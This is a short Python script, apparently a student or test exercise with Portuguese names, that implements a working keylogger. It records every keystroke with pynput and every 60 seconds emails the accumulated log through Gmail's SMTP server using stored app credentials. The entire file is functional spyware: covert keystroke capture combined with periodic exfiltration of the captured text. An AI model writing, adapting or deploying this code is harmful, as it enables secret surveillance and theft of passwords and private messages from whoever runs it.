import smtplib
from pynput import keyboard
from email.mime.text import MIMEText
from threading import Timer
import senha_app_gmail as sg


log = ""
senha = sg.senha_app
email_origem = sg.email
email_destino = sg.email

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "TESTE - Dados capturados pelo keylogger"
        msg['From'] = email_origem
        msg['To'] = email_destino
        try: 
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(email_origem, senha)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar!", e)

    log = ""

    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
            if key == keyboard.Key.space:
                log += (" ")
            elif key == keyboard.Key.enter:
                 log += ("\n")
            elif key == keyboard.Key.tab:
                log+=("\t")
            elif key == keyboard.Key.backspace:
                log+=("[<]")
            elif key == keyboard.Key.esc:
                log+=("[ESC]")
            else:
                log+=(f"[{key}]")

with keyboard.Listener(on_press=on_press) as Listener: 
    enviar_email()
    Listener.join()
